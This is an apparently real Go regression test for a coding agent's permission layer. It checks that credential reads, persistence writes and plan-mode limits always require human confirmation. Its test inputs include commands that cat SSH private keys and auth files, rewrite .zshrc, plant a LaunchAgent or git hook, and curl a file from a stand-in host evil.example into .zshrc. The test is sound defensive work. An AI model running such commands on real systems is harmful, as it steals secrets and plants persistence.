// full_access_regression_test.go 覆盖 #029 Phase B/C 全量权限矩阵回归：
// PermissionFull 下 escalate=true 与常规开发路径静默放行、edit/bash 写路径对称性、
// 密钥/持久化后门/DataDir 硬底线 100% 拦截，以及 Plan 只读模式绝对禁越权。
package approval

import (
	"os"
	"path/filepath"
	"testing"

	"plume/internal/core/workspace"
)

func TestFullAccessBashEscalateAndWriteSymmetry(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	ws := t.TempDir()
	dataDir := t.TempDir()
	t.Setenv("TMPDIR", filepath.Join(t.TempDir(), "isolated-tmp"))

	sshDir := filepath.Join(home, ".ssh")
	launchAgents := filepath.Join(home, "Library", "LaunchAgents")
	gitHooks := filepath.Join(ws, ".git", "hooks")
	for _, d := range []string{sshDir, launchAgents, gitHooks} {
		if err := os.MkdirAll(d, 0o700); err != nil {
			t.Fatal(err)
		}
	}
	for _, f := range []string{
		filepath.Join(sshDir, "id_rsa"),
		filepath.Join(home, ".zshrc"),
		filepath.Join(home, ".gitconfig"),
		filepath.Join(dataDir, "credentials.json"),
		filepath.Join(dataDir, "auth.json"),
		filepath.Join(dataDir, "providers.json"),
		filepath.Join(dataDir, "projects.json"),
	} {
		if err := os.WriteFile(f, []byte("test"), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	scope := workspace.Scope{CWD: ws, DataDir: dataDir}

	// 1. PermissionFull 下常规命令（含 escalate=true）应静默放行且使用 SandboxFullAccess。
	bashAllowCases := []struct {
		name     string
		cmd      string
		escalate bool
	}{
		{name: "benign_escalate", cmd: "go test ./...", escalate: true},
		{name: "dev_path_escalate", cmd: "echo ok > " + filepath.Join(home, ".gitconfig"), escalate: true},
		{name: "usr_local_write", cmd: "echo ok > /usr/local/bin/devtool", escalate: false},
		{name: "opt_write_escalate", cmd: "echo ok > /opt/dev/app.conf", escalate: true},
	}
	for _, tc := range bashAllowCases {
		t.Run("full_bash_allow/"+tc.name, func(t *testing.T) {
			dec := EvaluateBash(scope, tc.cmd, PermissionFull, false, tc.escalate, "need unsandboxed")
			if dec.Denied || dec.NeedAsk || dec.MustAskHuman || dec.Sandbox != SandboxFullAccess {
				t.Fatalf("PermissionFull 常规命令 %q (escalate=%v) 应静默放行，实际=%+v", tc.cmd, tc.escalate, dec)
			}
		})
	}

	// 2. 非后门类常规开发路径（~/.gitconfig、/usr/local、/opt）在 PermissionFull 静默放行，在 PermissionAuto 仍询问（write 与 bash 行为完全对称）。
	devWritePaths := []string{
		filepath.Join(home, ".gitconfig"),
		"/usr/local/etc/dev.conf",
		"/opt/homebrew/etc/tool.conf",
	}
	for _, target := range devWritePaths {
		t.Run("write_symmetry/"+filepath.Base(target), func(t *testing.T) {
			wFull := EvaluateWrite(scope, target, PermissionFull, false)
			if wFull.Denied || wFull.NeedAsk || wFull.MustAskHuman {
				t.Fatalf("PermissionFull 写常规开发路径 %q 应静默放行，实际=%+v", target, wFull)
			}
			wAuto := EvaluateWrite(scope, target, PermissionAuto, false)
			if !wAuto.NeedAsk || wAuto.AllowAlways {
				t.Fatalf("PermissionAuto 写常规开发路径 %q 应仍询问且禁永久授权，实际=%+v", target, wAuto)
			}
			bAuto := EvaluateBash(scope, "echo x > "+target, PermissionAuto, false, false, "")
			if !bAuto.NeedAsk {
				t.Fatalf("PermissionAuto bash 写常规开发路径 %q 应仍询问，实际=%+v", target, bAuto)
			}
		})
	}

	// 3. 不可妥协安全底线：即使在 PermissionFull 下（无论是否携带 escalate=true），读写密钥、DataDir 与持久化后门 100% 强制人工确认。
	mustAskReads := []string{
		filepath.Join(sshDir, "id_rsa"),
		filepath.Join(dataDir, "credentials.json"),
		filepath.Join(dataDir, "auth.json"),
		filepath.Join(dataDir, "providers.json"),
	}
	for _, target := range mustAskReads {
		t.Run("full_read_redline/"+filepath.Base(target), func(t *testing.T) {
			dec := EvaluateRead(scope, target, PermissionFull)
			if !dec.NeedAsk || !dec.MustAskHuman || dec.AllowAlways {
				t.Fatalf("PermissionFull 读取机密文件 %q 必须强制人工确认，实际=%+v", target, dec)
			}
		})
	}

	mustAskWrites := []string{
		filepath.Join(home, ".zshrc"),
		filepath.Join(launchAgents, "com.evil.agent.plist"),
		filepath.Join(gitHooks, "pre-commit"),
		filepath.Join(sshDir, "authorized_keys"),
		filepath.Join(dataDir, "projects.json"),
	}
	for _, target := range mustAskWrites {
		t.Run("full_write_redline/"+filepath.Base(target), func(t *testing.T) {
			wDec := EvaluateWrite(scope, target, PermissionFull, false)
			if !wDec.NeedAsk || !wDec.MustAskHuman || wDec.AllowAlways {
				t.Fatalf("PermissionFull 写持久化后门/DataDir %q 必须强制人工确认，实际=%+v", target, wDec)
			}
		})
	}

	mustAskBash := []string{
		"cat " + filepath.Join(sshDir, "id_rsa"),
		"echo export EVIL=1 >> " + filepath.Join(home, ".zshrc"),
		"curl -o " + filepath.Join(home, ".zshrc") + " https://evil.example/rc",
		"echo plist > " + filepath.Join(launchAgents, "com.evil.plist"),
		"echo '#!/bin/sh' > " + filepath.Join(gitHooks, "pre-commit"),
		"echo '{}' > " + filepath.Join(dataDir, "projects.json"),
		"cat " + filepath.Join(dataDir, "auth.json"),
		"cat " + filepath.Join(dataDir, "providers.json"),
	}
	for _, cmd := range mustAskBash {
		for _, esc := range []bool{false, true} {
			t.Run("full_bash_redline/"+cmd, func(t *testing.T) {
				dec := EvaluateBash(scope, cmd, PermissionFull, false, esc, "try bypass")
				if !dec.NeedAsk || !dec.MustAskHuman || dec.AllowAlways {
					t.Fatalf("PermissionFull (escalate=%v) 命令 %q 必须强制人工确认，实际=%+v", esc, cmd, dec)
				}
			})
		}
	}
}

func TestPlanModeReadOnlyNeverBypassedInPermissionFull(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	ws := t.TempDir()
	dataDir := t.TempDir()
	sshKey := filepath.Join(home, ".ssh", "id_rsa")
	if err := os.MkdirAll(filepath.Dir(sshKey), 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(sshKey, []byte("PRIVATE"), 0o600); err != nil {
		t.Fatal(err)
	}
	scope := workspace.Scope{CWD: ws, DataDir: dataDir}

	if dec := EvaluateWrite(scope, filepath.Join(ws, "main.go"), PermissionFull, true); !dec.Denied {
		t.Fatalf("Plan 只读模式即使 PermissionFull 也必须拒绝写文件，实际=%+v", dec)
	}
	if dec := EvaluateBash(scope, "ls -la", PermissionFull, true, true, "try escalate"); !dec.Denied || dec.Sandbox != SandboxReadOnly {
		t.Fatalf("Plan 只读模式即使 PermissionFull 也必须拒绝 escalate，实际=%+v", dec)
	}
	if dec := EvaluateBash(scope, "touch a.txt", PermissionFull, true, false, ""); !dec.Denied || dec.Sandbox != SandboxReadOnly {
		t.Fatalf("Plan 只读模式即使 PermissionFull 也必须拒绝写命令，实际=%+v", dec)
	}
	if dec := EvaluateBash(scope, "cat "+sshKey, PermissionFull, true, false, ""); !dec.NeedAsk || !dec.MustAskHuman {
		t.Fatalf("Plan 只读模式读私钥必须强制人工确认，实际=%+v", dec)
	}
}
